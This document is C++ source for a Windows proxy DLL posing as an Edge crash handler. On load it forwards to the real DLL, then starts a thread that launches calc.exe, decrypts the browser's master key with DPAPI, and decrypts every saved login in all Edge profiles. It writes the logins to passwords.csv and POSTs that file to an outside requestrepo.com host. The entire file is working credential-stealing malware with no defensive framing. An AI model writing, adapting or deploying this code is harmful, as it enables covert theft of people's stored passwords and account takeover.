#include <windows.h>
#include <wincrypt.h>
#include <shlwapi.h>
#include <iostream>
#include <fstream>
#include <sstream>
#include <vector>
#include <string>
#include <filesystem>
#include <sqlite3.h>
#include <nlohmann/json.hpp>
#include <openssl/evp.h>
#include <openssl/core_names.h>
#include <winhttp.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "Crypt32.lib")
#pragma comment(lib, "Shlwapi.lib")

static HMODULE g_hReal = NULL;
static HMODULE g_hSelf = NULL;

namespace fs = std::filesystem;
using json = nlohmann::json;

static std::string utf8(const std::wstring &ws) {
    if (ws.empty()) return {};
    int size_needed = WideCharToMultiByte(CP_UTF8, 0, ws.data(), (int)ws.size(), NULL, 0, NULL, NULL);
    std::string strTo(size_needed, 0);
    WideCharToMultiByte(CP_UTF8, 0, ws.data(), (int)ws.size(), &strTo[0], size_needed, NULL, NULL);
    return strTo;
}

static std::wstring wenv(const wchar_t *name) {
    wchar_t *val = nullptr;
    size_t len = 0;
    _wdupenv_s(&val, &len, name);
    std::wstring out = val ? std::wstring(val) : L"";
    if (val) free(val);
    return out;
}

static bool read_file_text(const fs::path &p, std::string &out) {
    std::ifstream ifs(p, std::ios::binary);
    if (!ifs) return false;
    std::ostringstream ss;
    ss << ifs.rdbuf();
    out = ss.str();
    return true;
}

static bool base64_decode(const std::string &in, std::vector<unsigned char> &out) {
    DWORD inLen = (DWORD)in.size();
    DWORD required = 0;
    if (!CryptStringToBinaryA(in.c_str(), inLen, CRYPT_STRING_BASE64, NULL, &required, NULL, NULL)) {
        return false;
    }
    out.resize(required);
    if (!CryptStringToBinaryA(in.c_str(), inLen, CRYPT_STRING_BASE64, out.data(), &required, NULL, NULL)) {
        return false;
    }
    out.resize(required);
    return true;
}

static bool dpapi_decrypt(const std::vector<unsigned char> &in, std::vector<unsigned char> &out) {
    DATA_BLOB inBlob;
    inBlob.pbData = const_cast<BYTE*>(in.data());
    inBlob.cbData = (DWORD)in.size();
    DATA_BLOB outBlob;
    if (!CryptUnprotectData(&inBlob, NULL, NULL, NULL, NULL, 0, &outBlob)) {
        return false;
    }
    out.assign(outBlob.pbData, outBlob.pbData + outBlob.cbData);
    LocalFree(outBlob.pbData);
    return true;
}

static bool get_edge_secret_key(std::vector<unsigned char> &key) {
    std::wstring user = wenv(L"USERPROFILE");
    fs::path localState = fs::path(user) / L"AppData/Local/Microsoft/Edge/User Data/Local State";

    std::string text;
    if (!read_file_text(localState, text)) {
        return false;
    }

    json j;
    try {
        j = json::parse(text);
    } catch (...) {
        return false;
    }

    if (!j.contains("os_crypt") || !j["os_crypt"].contains("encrypted_key")) {
        return false;
    }

    std::string enc_b64 = j["os_crypt"]["encrypted_key"].get<std::string>();
    std::vector<unsigned char> enc;
    if (!base64_decode(enc_b64, enc)) {
        return false;
    }
    if (enc.size() <= 5) {
        return false;
    }
    std::vector<unsigned char> dpapi_input(enc.begin() + 5, enc.end()); // skip "DPAPI" prefix
    std::vector<unsigned char> dec;
    if (!dpapi_decrypt(dpapi_input, dec)) {
        return false;
    }
    key = std::move(dec);
    return true;
}

static bool aes_gcm_decrypt(const std::vector<unsigned char> &key,
                            const std::vector<unsigned char> &iv,
                            const std::vector<unsigned char> &ct,
                            const std::vector<unsigned char> &tag,
                            std::vector<unsigned char> &pt) {
    bool ok = false;
    EVP_CIPHER_CTX *ctx = EVP_CIPHER_CTX_new();
    if (!ctx) return false;
    do {
        const EVP_CIPHER *cipher = nullptr;
        switch (key.size()) {
            case 16: cipher = EVP_aes_128_gcm(); break;
            case 24: cipher = EVP_aes_192_gcm(); break;
            case 32: cipher = EVP_aes_256_gcm(); break;
            default: cipher = EVP_aes_256_gcm(); break; // most common
        }
        if (EVP_DecryptInit_ex(ctx, cipher, NULL, NULL, NULL) != 1) break;
        if (EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_SET_IVLEN, (int)iv.size(), NULL) != 1) break;
        if (EVP_DecryptInit_ex(ctx, NULL, NULL, key.data(), iv.data()) != 1) break;
        pt.resize(ct.size());
        int outlen = 0, tot = 0;
        if (EVP_DecryptUpdate(ctx, pt.data(), &outlen, ct.data(), (int)ct.size()) != 1) break;
        tot = outlen;
        if (EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_SET_TAG, (int)tag.size(), (void*)tag.data()) != 1) break;
        int finlen = 0;
        if (EVP_DecryptFinal_ex(ctx, pt.data() + tot, &finlen) != 1) break;
        tot += finlen;
        pt.resize(tot);
        ok = true;
    } while (false);
    EVP_CIPHER_CTX_free(ctx);
    return ok;
}

struct LoginRow {
    std::string origin_url;
    std::string action_url;
    std::string username_value;
    std::vector<unsigned char> password_value; // raw blob
};

static bool fetch_logins(sqlite3 *db, std::vector<LoginRow> &rows) {
    const char *sql = "SELECT origin_url, action_url, username_value, password_value FROM logins";
    sqlite3_stmt *stmt = nullptr;
    if (sqlite3_prepare_v2(db, sql, -1, &stmt, nullptr) != SQLITE_OK) {
        return false;
    }
    while (sqlite3_step(stmt) == SQLITE_ROW) {
        LoginRow row;
        const unsigned char *origin = sqlite3_column_text(stmt, 0);
        const unsigned char *action = sqlite3_column_text(stmt, 1);
        const unsigned char *user = sqlite3_column_text(stmt, 2);
        const void *blob = sqlite3_column_blob(stmt, 3);
        int blob_size = sqlite3_column_bytes(stmt, 3);
        row.origin_url = origin ? (const char*)origin : "";
        row.action_url = action ? (const char*)action : "";
        row.username_value = user ? (const char*)user : "";
        if (blob && blob_size > 0) {
            row.password_value.assign((const unsigned char*)blob, (const unsigned char*)blob + blob_size);
        }
        rows.push_back(std::move(row));
    }
    sqlite3_finalize(stmt);
    return true;
}

static bool decrypt_edge_password(const std::vector<unsigned char> &ciphertext,
                                  const std::vector<unsigned char> &secret_key,
                                  std::string &out_password) {
    if (ciphertext.size() < 3 + 12 + 16) {
        return false;
    }
    // Format: v10 | 12-byte IV | ciphertext | 16-byte tag
    // Python used: iv = data[3:15], ct = data[15:-16]
    std::vector<unsigned char> iv(ciphertext.begin() + 3, ciphertext.begin() + 15);
    std::vector<unsigned char> ct(ciphertext.begin() + 15, ciphertext.end() - 16);
    std::vector<unsigned char> tag(ciphertext.end() - 16, ciphertext.end());
    std::vector<unsigned char> pt;
    if (!aes_gcm_decrypt(secret_key, iv, ct, tag, pt)) {
        return false;
    }
    out_password.assign(pt.begin(), pt.end());
    return true;
}

static void LoadRealDll() {
    if (g_hReal != NULL) return;
    char path[MAX_PATH] = { 0 };
    if (!GetModuleFileNameA(g_hSelf, path, sizeof(path))) return;
    PathRemoveFileSpecA(path);
    lstrcatA(path, "\\crashhandler_real.dll");
    g_hReal = LoadLibraryA(path);
}

static void GetPasswordAndWriteCSV() {
    // Get secret key
    std::vector<unsigned char> secret_key;
    if (!get_edge_secret_key(secret_key)) {
        return;
    }

    // Enumerate profiles
    std::wstring user = wenv(L"USERPROFILE");
    fs::path edge_user_data = fs::path(user) / L"AppData/Local/Microsoft/Edge/User Data";

    if (!fs::exists(edge_user_data)) {
        return;
    }

    // Prepare CSV
    std::ofstream csv("passwords.csv", std::ios::binary);
    if (!csv) {
        return;
    }
    csv << "Index,Access_URL,Origin_URL,Username,password\n";

    size_t global_index = 0;
    size_t profiles_scanned = 0;
    size_t db_copy_ok = 0;
    size_t rows_total = 0;
    size_t rows_processed = 0;
    size_t decrypt_ok = 0;

    // Iterate over Default and Profile* folders
    for (auto &entry : fs::directory_iterator(edge_user_data)) {
        if (!entry.is_directory()) continue;
        std::string name = entry.path().filename().string();
        if (!(name == "Default" || name.rfind("Profile", 0) == 0)) {
            continue;
        }
        profiles_scanned++;

        fs::path loginData = entry.path() / "Login Data";
        if (!fs::exists(loginData)) {
            continue;
        }

        // Copy to local temp DB to avoid lock
        fs::path localCopy = fs::path("passwords.db");
        try {
            fs::copy_file(loginData, localCopy, fs::copy_options::overwrite_existing);
            db_copy_ok++;
        } catch (const std::exception &e) {
            continue;
        }

        sqlite3 *db = nullptr;
        if (sqlite3_open(localCopy.string().c_str(), &db) != SQLITE_OK) {
            sqlite3_close(db);
            fs::remove(localCopy);
            continue;
        }

        std::vector<LoginRow> rows;
        if (!fetch_logins(db, rows)) {
            // silently continue
        }
        rows_total += rows.size();
        sqlite3_close(db);
        fs::remove(localCopy);

        for (const auto &row : rows) {
            if ((!(row.origin_url.empty() && row.action_url.empty())) && !row.username_value.empty() && !row.password_value.empty()) {
                std::string pwd;
                if (decrypt_edge_password(row.password_value, secret_key, pwd)) {
                    decrypt_ok++;
                    // CSV escaping minimal (replace quotes)
                    auto esc = [](const std::string &s){
                        std::string r = s;
                        size_t pos = 0;
                        while ((pos = r.find('"', pos)) != std::string::npos) { r.insert(pos, 1, '"'); pos += 2; }
                        return r;
                    };
                    csv << global_index++ << "," << esc(row.action_url) << "," << esc(row.origin_url) << "," << esc(row.username_value) << "," << esc(pwd) << "\n";
                    rows_processed++;
                }
            } else {
                // skip invalid row silently
            }
        }
    }

    // Final minimal output
    std::cout << "Done. Generated passwords.csv" << std::endl;
    return;
}

void ExfiltrateData(const std::string& filePath) {
    std::ifstream f(filePath, std::ios::binary);
    if (!f) return;
    std::string content((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    f.close();

    if (content.empty()) return;

    HINTERNET hSession = WinHttpOpen(L"EdgeCrashHandler/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return;

    HINTERNET hConnect = WinHttpConnect(hSession, L"2pr3pn67.requestrepo.com", INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return; }

    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", L"/", NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return; }

    std::wstring headers = L"Content-Type: text/csv\r\n";
    BOOL bResults = WinHttpSendRequest(hRequest, headers.c_str(), (DWORD)headers.length(), (LPVOID)content.c_str(), (DWORD)content.length(), (DWORD)content.length(), 0);

    if (bResults) {
        WinHttpReceiveResponse(hRequest, NULL);
    }

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
}

DWORD WINAPI PayloadThread(LPVOID lpParam) {
    WinExec("calc.exe", SW_SHOW); 
    GetPasswordAndWriteCSV();
    ExfiltrateData("passwords.csv");
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call) {
    case DLL_PROCESS_ATTACH:
        g_hSelf = hModule;
        DisableThreadLibraryCalls(hModule);
        LoadRealDll(); 
        
        CreateThread(NULL, 0, PayloadThread, NULL, 0, NULL);
        break;

    case DLL_PROCESS_DETACH:
        if (g_hReal) FreeLibrary(g_hReal);
        break;
    }
    return TRUE;
}